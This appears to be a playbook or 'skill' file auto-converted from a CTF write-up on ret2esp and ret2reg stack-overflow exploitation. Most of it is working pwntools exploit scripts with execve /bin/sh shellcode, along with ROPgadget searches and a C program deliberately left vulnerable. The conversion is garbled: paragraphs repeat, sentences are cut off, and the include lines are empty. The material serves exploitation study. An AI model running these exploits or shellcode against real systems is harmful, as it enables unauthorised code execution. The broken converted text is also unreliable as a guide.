---
id: challenge-ret2esp-ret2reg-d14a64
name: Ret2esp / Ret2reg (22b03e)
description: Because the ESP (Stack Pointer) always points to the top of the stack, this technique involves replacing the EIP (Instruction Pointer) with the address of a jmp esp or call esp instruction. By doing this, the shellcode is placed right after the overwritten EIP. When the ret instruction executes, ESP points to the next address, precisely where the shellcode is stored. If Address Space Layout Randomization (ASLR) is not enabled in Windows or Linux, it's possible to use jmp esp or call esp instructions found in shared libraries. However, with ASLR active, one might need to look within the vulnera
category: pwn
triggers: [ret2esp ret2reg, buffer_overflow, unknown, ret2esp, ret2reg]
tools: [python, pwntools, gdb]
artifacts: [.so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-ed445da51bc9
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Ret2esp / Ret2reg

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-ed445da51bc9.json` (`TECH-DD18B5E0C6AC0D4B`)
**Source validation:** `imported`

## When to use

- Ret2esp / Ret2reg
- buffer_overflow
- Unknown

## Steps

### 1. Lacking space

If you are lacking space to write after overwriting RIP (maybe just a few bytes), write an initial jmp shellcode like: And write the shellcode early in the stack. Documented artifact: sub rsp, 0x30 jmp rsp

### 2. Example

You can find an example of this technique in https://ir0nstone.gitbook.io/notes/types/stack/reliable-shellcode/using-rsp with a final exploit like: You can see another example of this technique in https://guyinatuxedo.github.io/17-stack\_pivot/xctf16\_b0verflow/index.html. There is a buffer overflow without NX enabled, it's used a gadget to reduce the address of $esp and then a jmp esp; to jump to the shellcode:

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

jmp_rsp = next(elf.search(asm('jmp rsp')))

payload = b'A' * 120
payload += p64(jmp_rsp)
payload += asm('''
    sub rsp, 10;
    jmp rsp;
''')

pause()
p.sendlineafter('RSP!\n', payload)
p.interactive()
```

### 3. Example (command 2)

You can find an example of this technique in https://ir0nstone.gitbook.io/notes/types/stack/reliable-shellcode/using-rsp with a final exploit like: You can see another example of this technique in https://guyinatuxedo.github.io/17-stack\_pivot/xctf16\_b0verflow/index.html. There is a buffer overflow without NX enabled, it's used a gadget to reduce the address of $esp and then a jmp esp; to jump to the shellcode:

```python
# From https://guyinatuxedo.github.io/17-stack_pivot/xctf16_b0verflow/index.html
from pwn import *

# Establish the target process
target = process('./b0verflow')
#gdb.attach(target, gdbscript = 'b *0x080485a0')

# The shellcode we will use
# I did not write this, it is from: http://shell-storm.org/shellcode/files/shellcode-827.php
shellcode = "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"

# Establish our rop gadgets

# 0x08048504 : jmp esp
jmpEsp = p32(0x08048504)

# 0x080484fd : push ebp ; mov ebp, esp ; sub esp, 0x24 ; ret
pivot = p32(0x80484fd)

# Make the payload

payload = ""
payload += jmpEsp # Our jmp esp gadget
payload += shellcode # Our shellcode
payload += "1"*(0x20 - len(shellcode)) # Filler between end of shellcode and saved return address
payload += pivot # Our pivot gadget

# Send our payload
target.sendline(payload)

# Drop to an interactive shell
target.interactive()
```

### 4. Ret2sp

In ARM64 there aren't instructions allowing to jump to the SP registry. It might be possible to find a gadget that moves sp to a registry and then jumps to that registry, but in the libc of my kali I couldn't find any gadget like that: {% code overflow="wrap" %} The only ones I discovered would change the value of the registry where sp was copied before jumping to it (so it would become useless):

```bash
for i in `seq 1 30`; do
    ROPgadget --binary /usr/lib/aarch64-linux-gnu/libc.so.6 | grep -Ei "[mov|add] x${i}, sp.* ; b[a-z]* x${i}( |$)";
done
```

### 5. Ret2reg

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```bash
ROPgadget --binary /usr/lib/aarch64-linux-gnu/libc.so.6 | grep -Ei " b[a-z]* x[0-9][0-9]?";
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

### 6. Ret2reg (command 2)

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```bash
// clang -o ret2x0 ret2x0.c -no-pie -fno-stack-protector -Wno-format-security -z execstack

#include 
#include 

void do_stuff(int do_arg){
    if (do_arg == 1)
        __asm__("br x0");
    return;
}

char* vulnerable_function() {
    char buffer[64];
    fgets(buffer, sizeof(buffer)*3, stdin);
    return buffer;
}

int main(int argc, char **argv) {
    char* b = vulnerable_function();
    do_stuff(2)
    return 0;
}
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

### 7. Ret2reg (command 3)

If a registry has an interesting address it's possible to jump to it just finding the adequate instruction. You could use something like: {% code overflow="wrap" %} In ARM64, it's x0 who stores the return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute. Example code: Checking the disassembly of the function it's possible to see that the address to the buffer (vulnerable to bof and controlled by the user) is stored in x

```python
from pwn import *

p = process('./ret2x0')
elf = context.binary = ELF('./ret2x0')

stack_offset = 72
shellcode = asm(shellcraft.sh())
br_x0 = p64(0x4006a0) # Addr of: br x0;
payload = shellcode + b"A" * (stack_offset - len(shellcode)) + br_x0

p.sendline(payload)
p.interactive()
```

**Expected:** return value of a function, so it could be that x0 stores the address of a buffer controlled by the user with a shellcode to execute.

## Placeholders to review

`RSP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
